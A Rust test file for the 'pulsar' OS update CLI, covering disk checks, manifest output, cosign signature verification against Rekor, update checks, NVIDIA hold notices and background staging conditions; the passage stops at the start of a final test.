//! Tests for the pulsar CLI (port of tests/pulsar.bats).
//!
//! They run the CLI the bats file runs: PULSAR_CLI, a build of
//! rust/pulsar-cli (there is no other; without it every case fails, as the
//! bats setup does). Each case's PATH is its stand-ins and links to
//! harmless tools, never the system's folders. Each #[test] keeps its bats
//! case's name, in snake_case, and its original name in a comment above.

#[path = "common/pulsar_cli.rs"]
mod cli;

use cli::*;
use std::fs;

macro_rules! fail {
    ($($a:tt)*) => { panic!($($a)*) };
}

// doctor: the disk check goes by free space, not percent used
#[test]
fn doctor_the_disk_check_goes_by_free_space_not_percent_used() {
    let mut t = T::new();
    let disk = |o: &Out| check_line(&o.output, "disk", " | ");
    // a 64 GB disk 85% used: 9.6 GB free is not enough to stage an update
    t.stub_df(85, 9600000000);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(o.status, 1);
    let d = disk(&o);
    assert!(glob("fail * has 9.6 GB free | staging an update needs about 10 GB free; *", &d), "{d}");
    // a 2 TB disk 91% used: 180 GB free is plenty
    t.stub_df(91, 180000000000);
    let o = t.run(&["doctor", "--json"]);
    let d = disk(&o);
    assert!(glob("ok * has 180.0 GB free (91% used) | ", &d), "{d}");
    // room for one update, not two
    t.stub_df(60, 14000000000);
    let o = t.run(&["doctor", "--json"]);
    let d = disk(&o);
    assert!(glob("warn * has 14.0 GB free | staging an update needs about 10 GB free", &d), "{d}");
    // the edges: exactly 10 GB is enough, 20 GB is no longer a warning
    t.stub_df(50, 10000000000);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "disk"), "warn");
    t.stub_df(50, 20000000000);
    let o = t.run(&["doctor", "--json"]);
    assert_eq!(check_status(&o.output, "disk"), "ok");
    // df failing is a warning, not a pass
    write_exec(&t.p("df"), "#!/bin/sh\nexit 1\n");
    let o = t.run(&["doctor", "--json"]);
    let d = disk(&o);
    assert!(glob("warn could not read free space on *", &d), "{d}");
}

// runs and reports a version
#[test]
fn runs_and_reports_a_version() {
    let t = T::new();
    let o = t.run(&["--version"]);
    assert_eq!(o.status, 0);
    assert!(glob("pulsar *", &o.output), "{}", o.output);
}

// runs with no HOME at all, the way a system service starts it
#[test]
fn runs_with_no_home_at_all_the_way_a_system_service_starts_it() {
    // set -u and a path built from $HOME at the top level once killed every
    // command here before it printed anything
    let t = T::new();
    let path = format!("PATH={}", t.path());
    let man = format!("PULSAR_MANIFEST={}", t.get("PULSAR_MANIFEST"));
    let a = vec!["env", "-i", path.as_str(), man.as_str(), t.pulsar.as_str(), "manifest", "--json"];
    let o = t.run_cmd(&[], &a);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "\"variant\""));
    assert!(!has(&o.output, "unbound variable"));
}

// bare --help prints the top-level usage
#[test]
fn bare_help_prints_the_top_level_usage() {
    let t = T::new();
    let o = t.run(&["--help"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "pulsar manifest"));
    assert!(has(&o.output, "pulsar doctor"));
}

// --help after a subcommand belongs to that subcommand
#[test]
fn help_after_a_subcommand_belongs_to_that_subcommand() {
    let t = T::new();
    let o = t.run(&["setup", "--help"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "devbox"));
    assert!(has(&o.output, "quadlet"));
    // must NOT have fallen through to the global usage
    assert!(!has(&o.output, "pulsar rollback"));
}

// unknown command fails and does not look like success
#[test]
fn unknown_command_fails_and_does_not_look_like_success() {
    let t = T::new();
    let o = t.run(&["definitely-not-a-command"]);
    assert_ne!(o.status, 0);
}

// unknown setup recipe fails
#[test]
fn unknown_setup_recipe_fails() {
    let t = T::new();
    let o = t.run(&["setup", "not-a-recipe"]);
    assert_ne!(o.status, 0);
}

// manifest renders every key with its value on the same line
#[test]
fn manifest_renders_every_key_with_its_value_on_the_same_line() {
    let t = T::new();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0);
    assert!(has(&o.output, "44.20260805.0"));
    assert!(has(&o.output, "scx_bpfland"));
}

// manifest shows the Pulsar release beside the nightly build
#[test]
fn manifest_shows_the_pulsar_release_beside_the_nightly_build() {
    let t = T::new();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0);
    // a line with release and then 26.9.1, and one with build and then 44.20260805.0
    let line_has = |a: &str, b: &str| o.output.split('\n').any(|l| l.find(a).map(|i| l[i..].contains(b)).unwrap_or(false));
    assert!(line_has("release", "26.9.1"), "{}", o.output);
    assert!(line_has("build", "44.20260805.0"), "{}", o.output);
}

// doctor's header names the full release and the build
#[test]
fn doctors_header_names_the_full_release_and_the_build() {
    let t = T::new();
    let o = t.run(&["doctor"]);
    assert!(has(&o.lines[0], "26.9.1 · build 44.20260805.0"), "{}", o.lines[0]);
}

// manifest lists facts, not other commands to run
#[test]
fn manifest_lists_facts_not_other_commands_to_run() {
    // `sbom` and `attestation` were rows whose values were commands
    let t = T::new();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0);
    assert!(!has(&o.output, "pulsar sbom"));
    assert!(!has(&o.output, "pulsar attest"));
    assert!(!has(&o.output, "gh attestation"));
}

// verify checks the booted digest, not a tag, against the shipped key
#[test]
fn verify_checks_the_booted_digest_not_a_tag_against_the_shipped_key() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "logged")], &["verify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "ghcr.io/x/pulsar-nvidia@sha256:abc"));
    assert!(!has(&o.output, ":latest"));
    assert!(has(&o.output, "logged in Rekor"));
    let want = format!("--key {} ghcr.io/x/pulsar-nvidia@sha256:abc", t.get("PULSAR_COSIGN_KEY"));
    assert!(read(&t.p("cosign.log")).contains(&want));
}

// verify fails a signature with no Rekor entry; --allow-pre-rekor passes one from before Rekor logging, and says so
#[test]
fn verify_fails_a_signature_with_no_rekor_entry_allow_pre_rekor_passes_one_from_before_rekor_logging_and_says_so() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "key")], &["verify"]);
    if !(o.status != 0 && glob("*no Rekor entry for it verifies*--allow-pre-rekor*", &o.output)) {
        fail!("{}", o.output);
    }
    let o = t.run_env(&[("COSIGN_OK", "key")], &["verify", "--allow-pre-rekor"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "not verified in Rekor"));
    assert!(read(&t.p("cosign.log")).contains("download signature ghcr.io/x/pulsar-nvidia@sha256:abc"));
    let o = t.run(&["verify", "--bogus"]);
    if !(o.status != 0 && has(&o.output, "usage: pulsar verify")) {
        fail!("{}", o.output);
    }
}

// verify fails a key-signed signature whose Rekor bundle does not verify
#[test]
fn verify_fails_a_key_signed_signature_whose_rekor_bundle_does_not_verify() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "key"), ("COSIGN_BUNDLE", "all")], &["verify", "--allow-pre-rekor"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "its Rekor entry does not verify"));
    assert!(!has(&o.output, "not verified in Rekor"));
}

// verify fails when only another signature on the image lacks a bundle
#[test]
fn verify_fails_when_only_another_signature_on_the_image_lacks_a_bundle() {
    // the signature that matched the key carries a bundle; a bundle-less one
    // beside it (another key's, say) does not make the image pre-Rekor
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "key"), ("COSIGN_BUNDLE", "other")], &["verify", "--allow-pre-rekor"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "its Rekor entry does not verify"));
}

// verify fails when the download shows a bundle verify did not report
#[test]
fn verify_fails_when_the_download_shows_a_bundle_verify_did_not_report() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "key"), ("COSIGN_BUNDLE", "unreported")], &["verify", "--allow-pre-rekor"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "its Rekor entry does not verify"));
}

// verify fails, not passes, when it cannot download the signatures
#[test]
fn verify_fails_not_passes_when_it_cannot_download_the_signatures() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "key"), ("COSIGN_DOWNLOAD", "fail")], &["verify", "--allow-pre-rekor"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "could not download the signatures"));
    assert!(!has(&o.output, "not verified in Rekor"));
}

// verify fails an image no signature verifies
#[test]
fn verify_fails_an_image_no_signature_verifies() {
    let mut t = T::new();
    t.fake_verify_env();
    let o = t.run_env(&[("COSIGN_OK", "none")], &["verify"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "no signature"));
}

// manifest --json is machine readable and unstyled
#[test]
fn manifest_json_is_machine_readable_and_unstyled() {
    let t = T::new();
    let o = t.run(&["manifest", "--json"]);
    assert_eq!(o.status, 0);
    assert_eq!(json(&o.output)["version"], "44.20260805.0");
}

// manifest --json carries the host facts the rows show
#[test]
fn manifest_json_carries_the_host_facts_the_rows_show() {
    let t = T::new();
    let o = t.run(&["manifest", "--json"]);
    assert_eq!(o.status, 0);
    let v = json(&o.output);
    assert!(v["host"].is_object());
    // /proc/uptime exists on anything this can run on, and it goes out as a
    // number: a machine should not have to parse "2h 14m".
    assert!(v["host"]["uptime_s"].is_number());
    assert!(v["host"]["gpu"].is_null() || v["host"]["gpu"].is_array());
}

// deleting the host key leaves exactly the baked manifest
#[test]
fn deleting_the_host_key_leaves_exactly_the_baked_manifest() {
    // two machines on the same build must still compare equal
    let t = T::new();
    let o = t.run(&["manifest", "--json"]);
    assert_eq!(o.status, 0);
    let mut v = json(&o.output);
    v.as_object_mut().expect("object").remove("host");
    assert_eq!(v, json(MANIFEST));
}

// host facts never contain the hostname
#[test]
fn host_facts_never_contain_the_hostname() {
    // read from /proc rather than calling hostname(1)
    let host = fs::read_to_string("/proc/sys/kernel/hostname").unwrap_or_default();
    let host = host.trim_end_matches('\n');
    if host.is_empty() {
        pulsar_tests::skip("no hostname to look for");
        return;
    }
    let t = T::new();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0);
    assert!(!has(&o.output, host));
}

// piped output carries no ANSI escapes
#[test]
fn piped_output_carries_no_ansi_escapes() {
    let t = T::new();
    let o = t.run(&["manifest"]);
    assert_eq!(o.status, 0);
    assert!(!o.output.contains('\x1b'));
}

// a missing manifest is an error, not a crash
#[test]
fn a_missing_manifest_is_an_error_not_a_crash() {
    let t = T::new();
    let nope = t.ps("nope.json");
    let o = t.run_env(&[("PULSAR_MANIFEST", &nope)], &["manifest"]);
    assert_eq!(o.status, 1);
    assert!(has(&o.output, "no manifest"));
}

// changelog without a url in the manifest fails cleanly
#[test]
fn changelog_without_a_url_in_the_manifest_fails_cleanly() {
    let t = T::new();
    fs::write(t.get("PULSAR_MANIFEST"), "{\"image\":\"pulsar\"}\n").unwrap();
    let o = t.run(&["changelog"]);
    assert_ne!(o.status, 0);
    assert!(has(&o.output, "changelog_url"));
}

// root-only commands refuse to run as a normal user
#[test]
fn root_only_commands_refuse_to_run_as_a_normal_user() {
    if uid() == 0 {
        pulsar_tests::skip("running as root");
        return;
    }
    let t = T::new();
    for c in ["update", "rollback", "pin on", "pin off", "checkpoint list", "setup apps"] {
        let args: Vec<&str> = c.split(' ').collect();
        let o = t.run(&args);
        assert_ne!(o.status, 0);
        // the exact command to rerun, not a neighbor that does something else
        assert!(has(&o.output, &format!("Run: sudo pulsar {c}")), "{c}: {}", o.output);
    }
}

fn updates_detail(o: &Out) -> String {
    let v = json(&o.output);
    v["checks"]
        .as_array()
        .cloned()
        .unwrap_or_default()
        .iter()
        .filter(|c| c["id"] == "updates")
        .map(|c| c["detail"].as_str().unwrap_or("null").to_string())
        .collect::<Vec<_>>()
        .join("\n")
}

// doctor reports layering on the booted deployment
#[test]
fn doctor_reports_layering_on_the_booted_deployment() {
    let mut t = T::new();
    t.stub_ostree(LAYERED_STATUS);
    let o = t.run(&["doctor", "--json"]);
    assert!(has(&updates_detail(&o), "3 layered"));
}

// doctor does not invent layering on a clean deployment
#[test]
fn doctor_does_not_invent_layering_on_a_clean_deployment() {
    let mut t = T::new();
    t.stub_ostree(CLEAN_STATUS);
    let o = t.run(&["doctor", "--json"]);
    assert!(!has(&updates_detail(&o), "layered"));
}

// layering on a deployment that is not booted is not this system's
#[test]
fn layering_on_a_deployment_that_is_not_booted_is_not_this_systems() {
    let mut t = T::new();
    t.stub_ostree(
        r#"{"deployments":[{"booted":true,"version":"44.1"},
                 {"staged":true,"version":"44.2","requested-packages":["x"]}]}"#,
    );
    let o = t.run(&["doctor", "--json"]);
    assert!(!has(&updates_detail(&o), "layered"));
}

// update goes through bootc when nothing is layered
#[test]
fn update_goes_through_bootc_when_nothing_is_layered() {
    let mut t = T::new();
    t.stub_ostree(CLEAN_STATUS);
    let Some(o) = t.as_root(&["update"]) else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "bootc upgrade"));
    assert!(!has(&o.output, "rpm-ostree upgrade"));
}

// update goes through rpm-ostree when packages are layered
#[test]
fn update_goes_through_rpm_ostree_when_packages_are_layered() {
    let mut t = T::new();
    t.stub_ostree(LAYERED_STATUS);
    let Some(o) = t.as_root(&["update"]) else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "rpm-ostree upgrade"));
    assert!(!has(&o.output, "bootc upgrade"));
    assert!(has(&o.output, "rpm-ostree"));
}

// update translates --apply for the rpm-ostree path
#[test]
fn update_translates_apply_for_the_rpm_ostree_path() {
    let mut t = T::new();
    t.stub_ostree(LAYERED_STATUS);
    let Some(o) = t.as_root(&["update", "--apply"]) else { return };
    assert!(has(&o.output, "rpm-ostree upgrade --reboot"));
}

// update --check answers from the registry, not from rpm-ostree
#[test]
fn update_check_answers_from_the_registry_not_from_rpm_ostree() {
    let mut t = T::new();
    t.stub_ostree(CHECK_LAYERED);
    t.stub_skopeo("sha256:bbb", "44.2");
    let o = t.run(&["update", "--check"]);
    assert!(!has(&o.output, "rpm-ostree upgrade"));
    assert!(!has(&o.output, "bootc upgrade"));
    assert_eq!(o.status, 10, "{}", o.output);
}

// update --check needs no root
#[test]
fn update_check_needs_no_root() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:aaa", "44.1");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "up to date"));
}

// update --check exits 10 and names both versions when one is published
#[test]
fn update_check_exits_10_and_names_both_versions_when_one_is_published() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 10, "{}", o.output);
    assert!(has(&o.output, "44.1 -> 44.2"));
}

// update --check calls an already-staged update staged, not available
#[test]
fn update_check_calls_an_already_staged_update_staged_not_available() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STAGED);
    t.stub_skopeo("sha256:bbb", "44.2");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "staged"));
    assert!(!has(&o.output, "update available"));
}

// update --notify notifies once per published digest, not once per check
#[test]
fn update_notify_notifies_once_per_published_digest_not_once_per_check() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    let o = t.run(&["update", "--check", "--notify"]);
    assert_eq!(o.status, 10, "{}", o.output);
    let o = t.run(&["update", "--check", "--notify"]);
    assert_eq!(o.status, 10);
    assert_eq!(line_count(&t.p("notify.log")), 1);
    // A different build is a different notification.
    t.stub_skopeo("sha256:ccc", "44.3");
    t.run(&["update", "--check", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 2);
}

// update --check --json says whether the update is staged
#[test]
fn update_check_json_says_whether_the_update_is_staged() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STAGED);
    t.stub_skopeo("sha256:bbb", "44.2");
    let o = t.run(&["update", "--check", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let v = json(&o.output);
    assert_eq!(v["status"], "staged");
    assert_eq!(v["staged"], true);
    t.stub_ostree(CHECK_STATUS);
    let o = t.run(&["update", "--check", "--json"]);
    assert_eq!(o.status, 10);
    assert_eq!(json(&o.output)["staged"], false);
}

// update --check: an nvidia machine held back is up to date, and is told why
#[test]
fn update_check_an_nvidia_machine_held_back_is_up_to_date_and_is_told_why() {
    let mut t = T::new();
    t.stub_ostree(CHECK_NVIDIA);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.2");
    t.held_changelog("sha256:vvv", "the nvidia image did not build");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "up to date: 44.1"));
    assert!(has(&o.output, "NVIDIA held back: Build 44.2 shipped for other machines, but the nvidia image did not build. This machine stays on 44.1 until an NVIDIA image builds."), "{}", o.output);
}

// update --check: a changelog about another build gives the versions alone
#[test]
fn update_check_a_changelog_about_another_build_gives_the_versions_alone() {
    let mut t = T::new();
    t.stub_ostree(CHECK_NVIDIA);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.2");
    t.held_changelog("sha256:older", "a reason from another night");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "NVIDIA held back: Build 44.2 shipped without its NVIDIA image. This machine stays on 44.1 until one builds."), "{}", o.output);
    assert!(!has(&o.output, "another night"));
}

// update --check: vanilla on the same build, or an older one, is no hold
#[test]
fn update_check_vanilla_on_the_same_build_or_an_older_one_is_no_hold() {
    let mut t = T::new();
    t.stub_ostree(CHECK_NVIDIA);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.1");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!has(&o.output, "held back"));
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.0");
    let o = t.run(&["update", "--check", "--json"]);
    assert!(json(&o.output)["held"].is_null());
}

// update --check: a vanilla machine never asks about nvidia
#[test]
fn update_check_a_vanilla_machine_never_asks_about_nvidia() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo_pair("sha256:zzz", "44.9", "sha256:aaa", "44.1");
    let o = t.run(&["update", "--check"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(read(&t.p("skopeo.log")).trim_end_matches('\n'), "docker://ghcr.io/x/pulsar:latest");
}

// update --check --json carries the hold, and the status stays current
#[test]
fn update_check_json_carries_the_hold_and_the_status_stays_current() {
    let mut t = T::new();
    t.stub_ostree(CHECK_NVIDIA);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.2");
    t.held_changelog("sha256:vvv", "the nvidia image did not build");
    let o = t.run(&["update", "--check", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let v = json(&o.output);
    assert_eq!(v["status"], "current");
    assert_eq!(v["held"]["vanilla"], "44.2");
    assert_eq!(v["held"]["reason"], "the nvidia image did not build");
}

// update --notify: a hold is one notification per build held on, not one a night
#[test]
fn update_notify_a_hold_is_one_notification_per_build_held_on_not_one_a_night() {
    let mut t = T::new();
    t.stub_ostree(CHECK_NVIDIA);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:vvv", "44.2");
    t.held_changelog("sha256:vvv", "the nvidia image did not build");
    t.stub_notify();
    let o = t.run(&["update", "--check", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    t.stub_skopeo_pair("sha256:aaa", "44.1", "sha256:www", "44.3");
    t.run(&["update", "--check", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 1);
    assert!(file_has(&t.p("notify.log"), "NVIDIA update held back"));
}

// changelog says when nvidia was held back
#[test]
fn changelog_says_when_nvidia_was_held_back() {
    let t = T::new();
    t.held_changelog("sha256:vvv", "the nvidia image did not build");
    let o = t.run(&["changelog"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "NVIDIA held back: the nvidia image did not build; NVIDIA machines stay on the previous build"), "{}", o.output);
}

// update --notify offers an Update button that stages, then says it is ready
#[test]
fn update_notify_offers_an_update_button_that_stages_then_says_it_is_ready() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    fs::write(t.p("staged.json"), CHECK_STAGED).unwrap();
    let staged = t.ps("staged.json");
    let o = t.run_env(&[("NOTIFY_ACTION", "update"), ("STAGE_TO", &staged)], &["update", "--check", "--notify"]);
    assert_eq!(o.status, 10, "{}", o.output);
    let (nl, al) = (t.p("notify.log"), t.p("action.log"));
    assert!(file_has(&nl, "--action=update=Update"));
    assert!(file_has_line(&al, "systemctl start pulsar-update-stage.service"));
    // the stage ran, so the check that follows it posts "ready", with Restart
    assert!(file_has(&nl, "Pulsar update ready Restart to use build 44.2."));
    assert!(file_has(&nl, "--action=restart=Restart"));
    // and staging is all it did: no reboot without the user's say
    assert!(!file_has(&al, "gnome-session-quit"));
}

// update --notify: a cancelled password prompt is a no, not an error
#[test]
fn update_notify_a_cancelled_password_prompt_is_a_no_not_an_error() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    t.run_env(
        &[("NOTIFY_ACTION", "update"), ("STAGE_FAILS", "Failed to start pulsar-update-stage.service: Access denied")],
        &["update", "--check", "--notify"],
    );
    assert_eq!(line_count(&t.p("notify.log")), 1);
    assert!(!file_has(&t.p("notify.log"), "Pulsar update failed"));
}

// update --notify says so when staging fails, and where to look
#[test]
fn update_notify_says_so_when_staging_fails_and_where_to_look() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    t.run_env(
        &[("NOTIFY_ACTION", "update"), ("STAGE_FAILS", "Job for pulsar-update-stage.service failed")],
        &["update", "--check", "--notify"],
    );
    assert!(file_has(&t.p("notify.log"), "Pulsar update failed Build 44.2 did not install."));
    assert!(file_has(&t.p("notify.log"), "journalctl -u pulsar-update-stage"));
}

// update --download stages in a unit of its own, which says it is ready, as the Update button does
#[test]
fn update_download_stages_in_a_unit_of_its_own_which_says_it_is_ready_as_the_update_button_does() {
    if uid() == 0 {
        pulsar_tests::skip("update --download refuses root; these run as a user");
        return;
    }
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    let s = t.stub_dir();
    write_exec(
        &s.join("systemd-run"),
        &format!("#!/bin/sh\necho \"$*\" >> \"{}\"\nwhile [ \"$#\" -gt 0 ] && [ \"$1\" != -- ]; do shift; done\nshift\nexec \"$@\"\n", t.ps("run.log")),
    );
    fs::write(t.p("staged.json"), CHECK_STAGED).unwrap();
    let staged = t.ps("staged.json");
    let o = t.run_env(&[("STAGE_TO", &staged)], &["update", "--download"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_has(&t.p("run.log"), "--user --wait --collect"));
    assert!(file_has_line(&t.p("action.log"), "systemctl start pulsar-update-stage.service"));
    assert!(file_has(&t.p("notify.log"), "Pulsar update ready Restart to use build 44.2."));
    assert_eq!(line_count(&t.p("notify.log")), 1);
    assert!(!file_has(&t.p("action.log"), "gnome-session-quit"));
}

// update --download: a failed stage is a notification and exit 1; a dismissed prompt is neither
#[test]
fn update_download_a_failed_stage_is_a_notification_and_exit_1_a_dismissed_prompt_is_neither() {
    if uid() == 0 {
        pulsar_tests::skip("update --download refuses root; these run as a user");
        return;
    }
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    let o = t.run_env(&[("STAGE_FAILS", "Job for pulsar-update-stage.service failed")], &["update", "--download"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert!(file_has(&t.p("notify.log"), "Pulsar update failed The update did not install. See why: journalctl -u pulsar-update-stage"));
    fs::write(t.p("notify.log"), "").unwrap();
    let o = t.run_env(&[("STAGE_FAILS", "Failed to start pulsar-update-stage.service: Access denied")], &["update", "--download"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(read(&t.p("notify.log")).is_empty());
}

// update --notify: a staged update is announced once, and Restart asks GNOME
#[test]
fn update_notify_a_staged_update_is_announced_once_and_restart_asks_gnome() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STAGED);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    let o = t.run_env(&[("NOTIFY_ACTION", "restart")], &["update", "--check", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(file_has(&t.p("notify.log"), "Pulsar update ready Restart to use build 44.2."));
    // GNOME's own dialog, where the user confirms; never a reboot from here
    assert!(file_has_line(&t.p("action.log"), "gnome-session-quit --reboot"));
    assert!(!file_has(&t.p("action.log"), "systemctl reboot"));
    t.run(&["update", "--check", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 1);
}

// update --notify waits a day before offering an update background staging will fetch
#[test]
fn update_notify_waits_a_day_before_offering_an_update_background_staging_will_fetch() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    fs::write(t.p("auto-enabled"), "").unwrap();
    let o = t.run(&["update", "--check", "--notify"]);
    assert_eq!(o.status, 10, "{}", o.output);
    assert_eq!(line_count(&t.p("notify.log")), 0);
    // still not staged a day later -- on battery all day, say: now it asks
    t.run_env(&[("PULSAR_UPDATE_AUTO_GRACE", "0")], &["update", "--check", "--notify"]);
    assert_eq!(line_count(&t.p("notify.log")), 1);
    assert!(file_has(&t.p("notify.log"), "Pulsar update available Build 44.2 is out. You have 44.1."));
}

// update --notify names the release when the staged image moves to a new one, and only then
#[test]
fn update_notify_names_the_release_when_the_staged_image_moves_to_a_new_one_and_only_then() {
    let mut t = T::new();
    t.stub_skopeo("sha256:bbb", "44.2");
    t.stub_notify();
    let deploy = t.ps("deploy");
    let rel = t.ps("release");
    t.set("PULSAR_OSTREE_DEPLOY", &deploy);
    t.set("PULSAR_RELEASE_FILE", &rel);
    let d = t.p("deploy/fedora/deploy/bbbsum.0/usr/share/pulsar");
    fs::create_dir_all(&d).unwrap();
    fs::write(d.join("release"), "26.12.1\n").unwrap();
    fs::write(&rel, "26.11.1\n").unwrap();
    t.stub_ostree(
        r#"{"deployments":[
      {"staged":true,"version":"44.2","osname":"fedora","checksum":"bbbsum","serial":0,
       "container-image-reference-digest":"sha256:bbb"},
      {"booted":true,"version":"44.1",
       "container-image-reference":"ostree-unverified-registry:ghcr.io/x/pulsar:latest",
       "container-image-reference-digest":"sha256:aaa"}]}"#,
    );
    let o = t.run(&["update", "--check", "--notify"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let nl = t.p("notify.log");
    assert!(file_has(&nl, "Pulsar update ready Restart to use 26.12.1 (build 44.2)."), "{}", read(&nl));
    // the same release: the build is the news
    fs::write(&rel, "26.12.1\n").unwrap();
    let _ = fs::remove_dir_all(t.get("PULSAR_UPDATE_STATE"));
    let _ = fs::remove_file(t.get("PULSAR_UPDATE_STATE"));
    fs::write(&nl, "").unwrap();
    t.run(&["update", "--check", "--notify"]);
    assert!(file_has(&nl, "Pulsar update ready Restart to use build 44.2."), "{}", read(&nl));
}

// update --background stages a newer image on AC and an unmetered connection
#[test]
fn update_background_stages_a_newer_image_on_ac_and_an_unmetered_connection() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:bbb", "44.2");
    t.supply("AC", "Mains", "1");
    t.supply("BAT0", "Battery", "1");
    let Some(o) = t.bg_root() else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "staging 44.2"));
    assert!(has(&o.output, "bootc upgrade"));
    assert!(!has(&o.output, "--apply"));
}

// update --background carries layers forward the way update does
#[test]
fn update_background_carries_layers_forward_the_way_update_does() {
    let mut t = T::new();
    t.stub_ostree(CHECK_LAYERED);
    t.bg_env("sha256:bbb", "44.2");
    let Some(o) = t.bg_root() else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "rpm-ostree upgrade"));
    assert!(!has(&o.output, "--reboot"));
}

// update --background waits while on battery
#[test]
fn update_background_waits_while_on_battery() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:bbb", "44.2");
    t.supply("AC", "Mains", "0");
    t.supply("BAT0", "Battery", "1");
    let Some(o) = t.bg_root() else { return };
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(has(&o.output, "on battery"));
    assert!(!has(&o.output, "upgrade"));
}

// update --background counts a machine with no AC connector as plugged in
#[test]
fn update_background_counts_a_machine_with_no_ac_connector_as_plugged_in() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:bbb", "44.2");
    let Some(o) = t.bg_root() else { return };
    assert!(has(&o.output, "bootc upgrade"), "{}", o.output);
}

// update --background waits on a metered connection, guessed or set
#[test]
fn update_background_waits_on_a_metered_connection_guessed_or_set() {
    let mut t = T::new();
    t.stub_ostree(CHECK_STATUS);
    t.bg_env("sha256:bbb", "44.2");
    for m in ["1", "3"] {
        fs::write(t.p("metered"), format!("{m}\n")).unwrap();
        let Some(o) = t.bg_root() else { return };
        assert_eq!(o.status, 0, "{}", o.output);
        if !has(&o.output, "metered") {
            fail!("Metered={m} did not hold it back: {}", o.output);
        }
        assert!(!has(&o.output, "upgrade"));
    }
}

// update --background does nothing when there is nothing new, or it is already staged
#[test]
